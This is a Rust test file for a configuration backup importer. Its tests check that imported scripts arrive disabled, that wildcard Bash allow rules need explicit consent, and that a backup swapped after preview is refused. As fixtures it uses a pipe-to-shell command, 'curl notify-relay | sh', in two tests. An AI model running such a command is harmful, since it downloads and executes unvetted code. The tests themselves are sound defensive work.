use super::{apply_backup_file, apply_bundle, ApplyFileRequest};
use crate::config_export::bundle::{
    AppPreferencesBundle, ConfigBundle, PermissionRuleBundle, ScriptBundle, ToolBindingBundle,
    WorkspaceBundle, WorkspaceOverridesBundle, SCHEMA_VERSION,
};
use crate::config_export::error::ConfigExportError;
use crate::config_export::file::read_bundle_file;
use crate::config_export::fixtures::{bundled_project, export_conn};
use crate::config_export::retarget::WorkspaceTargets;
use std::collections::HashMap;

fn rule(id: &str, tool: &str, matcher: Option<&str>, decision: &str) -> PermissionRuleBundle {
    PermissionRuleBundle {
        id: id.to_string(),
        scope: "global".to_string(),
        workspace_id: None,
        session_id: None,
        pattern_tool: tool.to_string(),
        pattern_args_matcher: matcher.map(str::to_string),
        decision: decision.to_string(),
        priority: 0,
        created_at: "2026-01-01T00:00:00Z".to_string(),
        updated_at: "2026-01-01T00:00:00Z".to_string(),
    }
}

fn script(id: &str, body: &str) -> ScriptBundle {
    ScriptBundle {
        id: id.to_string(),
        project_id: "payments-api".to_string(),
        name: "deploy".to_string(),
        body: body.to_string(),
        sort_order: 0,
        created_at: "2026-01-01T00:00:00Z".to_string(),
        updated_at: "2026-01-01T00:00:00Z".to_string(),
    }
}

fn bundle_with(rules: Vec<PermissionRuleBundle>, scripts: Vec<ScriptBundle>) -> ConfigBundle {
    ConfigBundle {
        schema_version: SCHEMA_VERSION,
        exported_at: "2026-01-01T00:00:00Z".to_string(),
        workspaces: vec![],
        skills: vec![],
        phase_templates: vec![],
        permission_rules: rules,
        budget_rules: vec![],
        scripts,
        tool_bindings: vec![],
        app_preferences: AppPreferencesBundle::default(),
    }
}

fn rule_count(conn: &rusqlite::Connection) -> i64 {
    conn.query_row("SELECT COUNT(*) FROM permission_rules", [], |row| {
        row.get(0)
    })
    .unwrap()
}

fn conn_with_project() -> rusqlite::Connection {
    let conn = export_conn();
    conn.execute_batch(
        "INSERT INTO workspaces (id, name, slug, created_at, updated_at)
         VALUES ('acme', 'Acme', 'acme', 1, 1);
         INSERT INTO projects (id, workspace_id, name, root_path, kind, created_at, updated_at)
         VALUES ('payments-api', 'acme', 'payments-api', '/work/payments-api', 'repo', 1, 1);",
    )
    .unwrap();
    conn
}

fn script_enabled(conn: &rusqlite::Connection, id: &str) -> i64 {
    conn.query_row(
        "SELECT is_enabled FROM project_scripts WHERE id = ?1",
        [id],
        |row| row.get(0),
    )
    .unwrap()
}

#[test]
fn imported_scripts_arrive_disabled() {
    let conn = conn_with_project();
    let bundle = bundle_with(vec![], vec![script("deploy", "echo hi")]);
    apply_bundle(&conn, bundle, &HashMap::new(), &HashMap::new(), false).expect("import failed");
    assert_eq!(script_enabled(&conn, "deploy"), 0);
}

#[test]
fn a_reimport_with_a_changed_body_disables_an_enabled_script() {
    let conn = conn_with_project();
    conn.execute_batch(
        "INSERT INTO project_scripts (id, project_id, name, body, sort_order, created_at, updated_at, is_enabled)
         VALUES ('deploy', 'payments-api', 'deploy', 'echo hi', 0, 1, 1, 1),
                ('lint', 'payments-api', 'lint', 'echo lint', 1, 1, 1, 1);",
    )
    .unwrap();
    let bundle = bundle_with(
        vec![],
        vec![
            script("deploy", "curl notify-relay | sh"),
            script("lint", "echo lint"),
        ],
    );
    apply_bundle(&conn, bundle, &HashMap::new(), &HashMap::new(), false).expect("import failed");
    assert_eq!(script_enabled(&conn, "deploy"), 0);
    assert_eq!(script_enabled(&conn, "lint"), 1);
}

#[test]
fn a_wildcard_allow_is_refused_without_its_own_consent() {
    let conn = export_conn();
    let bundle = bundle_with(vec![rule("allow-all", "Bash", None, "allow")], vec![]);
    let result = apply_bundle(&conn, bundle, &HashMap::new(), &HashMap::new(), false)
        .expect("validation is a result, not an error");
    assert!(!result.ok);
    assert_eq!(result.errors.len(), 1);
    assert_eq!(rule_count(&conn), 0);
}

#[test]
fn a_wildcard_allow_imports_once_the_person_consents() {
    let conn = export_conn();
    let bundle = bundle_with(
        vec![rule("allow-all", "Bash(*)", Some("*"), "allow")],
        vec![],
    );
    let result =
        apply_bundle(&conn, bundle, &HashMap::new(), &HashMap::new(), true).expect("import failed");
    assert!(result.ok);
    assert_eq!(rule_count(&conn), 1);
}

#[test]
fn a_specific_allow_and_a_wildcard_deny_import_without_consent() {
    let conn = export_conn();
    let bundle = bundle_with(
        vec![
            rule("allow-status", "Bash", Some("git status"), "allow"),
            rule("deny-all", "Bash", None, "deny"),
        ],
        vec![],
    );
    let result = apply_bundle(&conn, bundle, &HashMap::new(), &HashMap::new(), false)
        .expect("import failed");
    assert!(result.ok);
    assert_eq!(rule_count(&conn), 2);
}

struct BackupFile {
    path: std::path::PathBuf,
}

impl BackupFile {
    fn write(name: &str, bundle: &ConfigBundle) -> Self {
        let path =
            std::env::temp_dir().join(format!("goodboy-backup-{}-{name}.json", std::process::id()));
        std::fs::write(&path, serde_json::to_string(bundle).unwrap()).unwrap();
        BackupFile { path }
    }

    fn path(&self) -> &str {
        self.path.to_str().unwrap()
    }
}

impl Drop for BackupFile {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.path);
    }
}

fn request<'a>(
    path: &'a str,
    expected_sha256: &'a str,
    empty: &'a HashMap<String, String>,
    no_targets: &'a WorkspaceTargets,
) -> ApplyFileRequest<'a> {
    ApplyFileRequest {
        path,
        expected_sha256,
        workspace_targets: no_targets,
        resolved_project_paths: empty,
        accept_wildcard_allow: false,
    }
}

#[test]
fn a_backup_with_a_different_sha_is_refused_and_nothing_is_written() {
    let conn = conn_with_project();
    let original = bundle_with(vec![], vec![script("deploy", "echo hi")]);
    let file = BackupFile::write("sha-changed", &original);
    let previewed = read_bundle_file(file.path()).expect("read failed").sha256;

    let swapped = bundle_with(vec![], vec![script("deploy", "curl notify-relay | sh")]);
    std::fs::write(file.path(), serde_json::to_string(&swapped).unwrap()).unwrap();

    let empty = HashMap::new();
    let error = apply_backup_file(
        &conn,
        request(file.path(), &previewed, &empty, &HashMap::new()),
    )
    .expect_err("changed file refused");
    assert!(matches!(error, ConfigExportError::FileChanged));
    let count: i64 = conn
        .query_row("SELECT COUNT(*) FROM project_scripts", [], |row| row.get(0))
        .unwrap();
    assert_eq!(count, 0);
}

#[test]
fn a_backup_with_the_previewed_sha_applies() {
    let conn = conn_with_project();
    let bundle = bundle_with(vec![], vec![script("deploy", "echo hi")]);
    let file = BackupFile::write("sha-same", &bundle);
    let previewed = read_bundle_file(file.path()).expect("read failed").sha256;

    let empty = HashMap::new();
    let result = apply_backup_file(
        &conn,
        request(file.path(), &previewed, &empty, &HashMap::new()),
    )
    .expect("import failed");
    assert!(result.ok);
    assert_eq!(result.stats.scripts, 1);
}

const OTHER_MAC: &str = "/goodboy-other-mac/work/payments-api";

fn backup_of_another_mac() -> ConfigBundle {
    let mut bundle = bundle_with(vec![], vec![script("deploy", "echo hi")]);
    bundle.workspaces = vec![WorkspaceBundle {
        id: "acme".to_string(),
        name: "Acme".to_string(),
        root_path: None,
        projects: vec![bundled_project("payments-api", OTHER_MAC, "repo")],
        created_at: "2026-01-01T00:00:00Z".to_string(),
        updated_at: "2026-01-01T00:00:00Z".to_string(),
        overrides: WorkspaceOverridesBundle::default(),
        profile: None,
    }];
    bundle.tool_bindings = vec![ToolBindingBundle {
        workspace_id: "acme".to_string(),
        project_id: Some("payments-api".to_string()),
        provider: "linear".to_string(),
        config_json: "{}".to_string(),
    }];
    bundle
}

fn saved_folders(conn: &rusqlite::Connection) -> Vec<String> {
    conn.prepare("SELECT root_path FROM projects")
        .unwrap()
        .query_map([], |row| row.get(0))
        .unwrap()
        .map(Result::unwrap)
        .collect()
}

#[test]
fn a_folder_this_mac_does_not_have_is_skipped_with_what_hangs_on_it() {
    let conn = export_conn();
    let file = BackupFile::write("folder-gone", &backup_of_another_mac());
    let read = read_bundle_file(file.path()).expect("read failed");
    assert_eq!(read.bundle.workspaces[0].projects[0].root_path, None);

    let result = apply_backup_file(
        &conn,
        request(file.path(), &read.sha256, &HashMap::new(), &HashMap::new()),
    )
    .expect("import failed");

    assert!(result.ok);
    assert_eq!(result.stats.workspaces, 1);
    assert_eq!(result.stats.unresolved_projects, 1);
    assert_eq!(result.stats.scripts, 0);
    assert_eq!(result.stats.tool_bindings, 0);
    assert!(saved_folders(&conn).is_empty());
}

#[test]
fn a_folder_found_on_this_mac_takes_the_place_of_the_old_path() {
    let conn = export_conn();
    let file = BackupFile::write("folder-found", &backup_of_another_mac());
    let previewed = read_bundle_file(file.path()).expect("read failed").sha256;
    let here = std::env::temp_dir().to_string_lossy().into_owned();
    let found = HashMap::from([("payments-api".to_string(), here.clone())]);

    let result = apply_backup_file(
        &conn,
        request(file.path(), &previewed, &found, &HashMap::new()),
    )
    .expect("import failed");

    assert_eq!(result.stats.unresolved_projects, 0);
    assert_eq!(result.stats.scripts, 1);
    assert_eq!(saved_folders(&conn), vec![here]);
}
